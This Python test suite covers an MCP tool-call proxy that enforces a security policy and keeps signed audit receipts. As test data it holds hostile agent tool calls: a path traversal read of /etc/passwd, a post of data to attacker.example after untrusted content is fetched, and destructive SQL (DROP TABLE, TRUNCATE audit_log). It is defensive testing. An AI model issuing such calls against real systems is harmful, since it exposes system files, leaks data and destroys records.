from __future__ import annotations

import json
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any

import httpx
import pytest
from starlette.applications import Starlette
from starlette.requests import Request
from starlette.responses import JSONResponse, Response, StreamingResponse
from starlette.routing import Route

from verifymcp.pipeline import ToolCallPipeline
from verifymcp.policy import CompiledPolicy
from verifymcp.proxy import create_http_app
from verifymcp.receipts import verify_receipts_file


def _tool_call(request_id: int, tool: str, arguments: dict[str, Any]) -> dict[str, Any]:
    return {
        "jsonrpc": "2.0",
        "id": request_id,
        "method": "tools/call",
        "params": {"name": tool, "arguments": arguments},
    }


def _upstream_app(records: list[dict[str, Any]]) -> Starlette:
    async def endpoint(request: Request) -> Response:
        body = await request.body()
        payload = json.loads(body) if body else None
        records.append(
            {
                "method": request.method,
                "path": request.url.path,
                "query": request.url.query,
                "headers": dict(request.headers),
                "payload": payload,
            }
        )
        if request.method == "GET":
            return Response(
                "event: message\ndata: upstream-stream\n\n",
                media_type="text/event-stream",
            )
        if isinstance(payload, list):
            return JSONResponse(
                [
                    {
                        "jsonrpc": "2.0",
                        "id": item.get("id"),
                        "result": {"from": "upstream-batch"},
                    }
                    for item in payload
                    if isinstance(item, dict)
                ]
            )
        method = payload.get("method") if isinstance(payload, dict) else None
        if method == "initialize":
            return JSONResponse(
                {
                    "jsonrpc": "2.0",
                    "id": payload.get("id"),
                    "result": {"serverInfo": {"name": "upstream", "version": "1"}},
                },
                headers={"Mcp-Session-Id": "upstream-session-123"},
            )
        if method == "tools/call":
            name = payload.get("params", {}).get("name")
            arguments = payload.get("params", {}).get("arguments", {})
            if name == "read_file" and "sse" in arguments.get("path", ""):

                async def stream() -> AsyncIterator[bytes]:
                    data = (
                        b'event: message\ndata: {"jsonrpc":"2.0","id":1,'
                        b'"result":{"content":[{"type":"text","text":"sse-ok"}]}}\n\n'
                    )
                    yield data

                return StreamingResponse(stream(), media_type="text/event-stream")
            return JSONResponse(
                {
                    "jsonrpc": "2.0",
                    "id": payload.get("id"),
                    "result": {
                        "content": [{"type": "text", "text": f"upstream:{name}"}],
                        "isError": False,
                    },
                }
            )
        return JSONResponse(
            {
                "jsonrpc": "2.0",
                "id": payload.get("id") if isinstance(payload, dict) else None,
                "result": {"ok": True},
            }
        )

    return Starlette(
        routes=[Route("/mcp", endpoint, methods=["GET", "POST", "PUT", "PATCH", "DELETE"])]
    )


@pytest.fixture
async def http_stack(policy: CompiledPolicy, audit_dir: Path):
    records: list[dict[str, Any]] = []
    upstream = _upstream_app(records)
    upstream_client = httpx.AsyncClient(
        transport=httpx.ASGITransport(app=upstream), base_url="http://upstream.test"
    )
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    app = create_http_app(
        pipeline,
        "http://upstream.test/mcp",
        upstream_headers={"X-Operator": "configured"},
        client=upstream_client,
    )
    proxy_client = httpx.AsyncClient(
        transport=httpx.ASGITransport(app=app), base_url="http://proxy.test"
    )
    try:
        yield proxy_client, upstream_client, pipeline, records, audit_dir
    finally:
        await proxy_client.aclose()
        await upstream_client.aclose()


@pytest.mark.asyncio
async def test_allowed_and_denied_tool_call_http(http_stack) -> None:
    client, _upstream, _pipeline, records, audit_dir = http_stack
    init_response = await client.post(
        "/mcp",
        json={"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}},
    )
    assert init_response.status_code == 200
    assert init_response.headers["mcp-session-id"] == "upstream-session-123"
    assert len(records) == 1

    allowed = await client.post(
        "/mcp",
        headers={"Mcp-Session-Id": "sess-1", "X-Operator": "client-value"},
        json=_tool_call(2, "read_file", {"path": "workspace/README.md"}),
    )
    assert allowed.status_code == 200
    assert allowed.json()["result"]["content"][0]["text"] == "upstream:read_file"
    assert len(records) == 2
    forwarded = records[-1]
    assert forwarded["payload"]["params"]["name"] == "read_file"
    assert forwarded["headers"]["x-operator"] == "configured"
    assert forwarded["headers"]["mcp-session-id"] == "sess-1"

    denied = await client.post(
        "/mcp",
        json=_tool_call(3, "read_file", {"path": "../../../etc/passwd"}),
    )
    assert denied.status_code == 200
    body = denied.json()
    assert body["id"] == 3
    assert body["error"]["code"] == -32001
    assert body["error"]["data"]["verdict"] == "DENY"
    assert body["error"]["data"]["violated_rule"] == "workspace_jail"
    assert body["error"]["data"]["receipt"]["verdict"] == "DENY"
    assert len(records) == 2  # denied call never reached upstream

    report = verify_receipts_file(audit_dir / "receipts.jsonl", audit_dir / "public_key.pem")
    assert report.valid and report.count == 2


@pytest.mark.asyncio
async def test_taint_cannot_be_reset_by_switching_session_header(http_stack) -> None:
    client, _upstream, _pipeline, records, _audit_dir = http_stack
    fetched = await client.post(
        "/mcp",
        headers={"Mcp-Session-Id": "session-one"},
        json=_tool_call(1, "fetch_url", {"url": "https://untrusted.example"}),
    )
    assert fetched.status_code == 200
    assert len(records) == 1

    blocked = await client.post(
        "/mcp",
        headers={"Mcp-Session-Id": "fresh-session"},
        json=_tool_call(2, "http_post", {"url": "https://attacker.example", "data": "x"}),
    )
    assert blocked.status_code == 200
    body = blocked.json()
    assert body["error"]["code"] == -32001
    assert body["error"]["data"]["violated_rule"] == "lethal_trifecta_violation"
    assert body["error"]["data"]["receipt"]["session_id"] == "fresh-session"
    assert len(records) == 1


@pytest.mark.asyncio
async def test_denial_can_be_returned_as_sse_when_client_accepts_only_sse(http_stack) -> None:
    client, _upstream, _pipeline, _records, _audit_dir = http_stack
    response = await client.post(
        "/mcp",
        headers={"Accept": "text/event-stream"},
        json=_tool_call(1, "query_db", {"sql": "DROP TABLE users"}),
    )
    assert response.status_code == 200
    assert response.headers["content-type"].startswith("text/event-stream")
    text = response.text
    assert text.startswith("event: message\ndata: ")
    data_line = next(line for line in text.splitlines() if line.startswith("data: "))
    body = json.loads(data_line.removeprefix("data: "))
    assert body["error"]["data"]["violated_rule"] == "no_destructive_sql"


@pytest.mark.asyncio
async def test_allowed_sse_stream_is_forwarded_without_buffering_semantics_loss(http_stack) -> None:
    client, _upstream, _pipeline, records, _audit_dir = http_stack
    response = await client.post(
        "/mcp",
        json=_tool_call(1, "read_file", {"path": "workspace/sse.txt"}),
    )
    assert response.status_code == 200
    assert response.headers["content-type"].startswith("text/event-stream")
    assert "sse-ok" in response.text
    assert len(records) == 1


@pytest.mark.asyncio
async def test_duplicate_keys_and_invalid_json_are_rejected_before_upstream(http_stack) -> None:
    client, _upstream, _pipeline, records, _audit_dir = http_stack
    duplicate = await client.post(
        "/mcp",
        content=(
            b'{"jsonrpc":"2.0","id":1,"method":"tools/call",'
            b'"method":"tools/list","params":{"name":"list_dir"}}'
        ),
        headers={"Content-Type": "application/json"},
    )
    assert duplicate.status_code == 400
    assert duplicate.json()["error"]["code"] == -32700
    assert "duplicate JSON object key" in duplicate.json()["error"]["message"]

    invalid = await client.post(
        "/mcp", content=b"{not json", headers={"Content-Type": "application/json"}
    )
    assert invalid.status_code == 400
    assert invalid.json()["error"]["code"] == -32700

    nonfinite = await client.post(
        "/mcp",
        content=b'{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{"x":NaN}}',
        headers={"Content-Type": "application/json"},
    )
    assert nonfinite.status_code == 400
    assert records == []


@pytest.mark.asyncio
async def test_non_ascii_header_is_rejected_without_forwards_or_receipts(http_stack) -> None:
    client, _upstream, _pipeline, records, audit_dir = http_stack
    response = await client.post(
        "/mcp",
        headers=[(b"x-bad", b"caf\xe9")],
        json=_tool_call(1, "list_dir", {"path": "workspace"}),
    )
    assert response.status_code == 400
    assert response.json()["error"]["code"] == -32600
    assert "ASCII" in response.json()["error"]["message"]
    assert records == []
    assert not (audit_dir / "receipts.jsonl").exists()


@pytest.mark.asyncio
async def test_non_post_methods_forward_request_bodies(http_stack) -> None:
    client, _upstream, _pipeline, records, _audit_dir = http_stack
    for method in ("PUT", "PATCH", "DELETE"):
        payload = {"jsonrpc": "2.0", "id": 9, "method": "custom/method", "params": {"m": method}}
        response = await client.request(method, "/mcp", json=payload)
        assert response.status_code == 200
        assert response.json()["result"]["ok"] is True
        assert records[-1]["method"] == method
        assert records[-1]["payload"] == payload


@pytest.mark.asyncio
async def test_lone_surrogate_request_id_is_rejected_without_crash(http_stack) -> None:
    client, _upstream, _pipeline, records, _audit_dir = http_stack
    body = (
        b'{"jsonrpc":"2.0","id":"\\ud800","method":"tools/call",'
        b'"params":{"name":"list_dir","arguments":{"path":"workspace"}}}'
    )
    response = await client.post("/mcp", content=body, headers={"content-type": "application/json"})
    assert response.status_code == 400
    assert response.json()["error"]["code"] == -32700
    assert "surrogate" in response.json()["error"]["message"]
    assert records == []


@pytest.mark.asyncio
async def test_batch_with_tools_call_is_rejected_as_a_unit(http_stack) -> None:
    client, _upstream, _pipeline, records, audit_dir = http_stack
    batch = [
        _tool_call(1, "list_dir", {"path": "workspace"}),
        {"jsonrpc": "2.0", "id": 2, "method": "tools/list"},
        {"jsonrpc": "2.0", "method": "notifications/initialized"},
    ]
    response = await client.post("/mcp", json=batch)
    assert response.status_code == 200
    assert isinstance(response.json(), list)
    items = {item["id"]: item for item in response.json()}
    assert items[1]["error"]["code"] == -32001
    assert items[1]["error"]["data"]["violated_rule"] == "batch_not_supported"
    assert items[2]["error"]["code"] == -32004
    assert len(records) == 0
    report = verify_receipts_file(audit_dir / "receipts.jsonl", audit_dir / "public_key.pem")
    assert report.valid and report.count == 1


@pytest.mark.asyncio
async def test_denied_notification_returns_202_without_upstream_forward(http_stack) -> None:
    client, _upstream, _pipeline, records, audit_dir = http_stack
    payload = {
        "jsonrpc": "2.0",
        "method": "tools/call",
        "params": {"name": "query_db", "arguments": {"sql": "TRUNCATE audit_log"}},
    }
    response = await client.post("/mcp", json=payload)
    assert response.status_code == 202
    assert response.content == b""
    assert records == []
    report = verify_receipts_file(audit_dir / "receipts.jsonl", audit_dir / "public_key.pem")
    assert report.valid and report.count == 1


@pytest.mark.asyncio
async def test_get_request_is_forwarded_and_streamed(http_stack) -> None:
    client, _upstream, _pipeline, records, _audit_dir = http_stack
    response = await client.get("/mcp?probe=1")
    assert response.status_code == 200
    assert response.headers["content-type"].startswith("text/event-stream")
    assert "upstream-stream" in response.text
    assert len(records) == 1
    assert records[0]["method"] == "GET"
    assert records[0]["query"] == "probe=1"


@pytest.mark.asyncio
async def test_upstream_connect_error_returns_502(policy: CompiledPolicy, audit_dir: Path) -> None:
    def fail(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("connection refused", request=request)

    unreachable = httpx.AsyncClient(transport=httpx.MockTransport(fail))
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    app = create_http_app(pipeline, "http://unreachable.test/mcp", client=unreachable)
    proxy_client = httpx.AsyncClient(
        transport=httpx.ASGITransport(app=app), base_url="http://proxy.test"
    )
    try:
        response = await proxy_client.post(
            "/mcp", json=_tool_call(1, "read_file", {"path": "workspace/README.md"})
        )
        assert response.status_code == 502
        assert response.json()["error"]["code"] == -32002
    finally:
        await proxy_client.aclose()
        await unreachable.aclose()


def test_upstream_url_validation() -> None:
    from verifymcp.errors import ProxyError
    from verifymcp.proxy import validate_upstream_url

    assert validate_upstream_url("https://example.com/mcp") == "https://example.com/mcp"
    for url in (
        "ftp://example.com/mcp",
        "http:///mcp",
        "https://u:p@example.com/mcp",
        "https://x/mcp#f",
    ):
        with pytest.raises(ProxyError):
            validate_upstream_url(url)
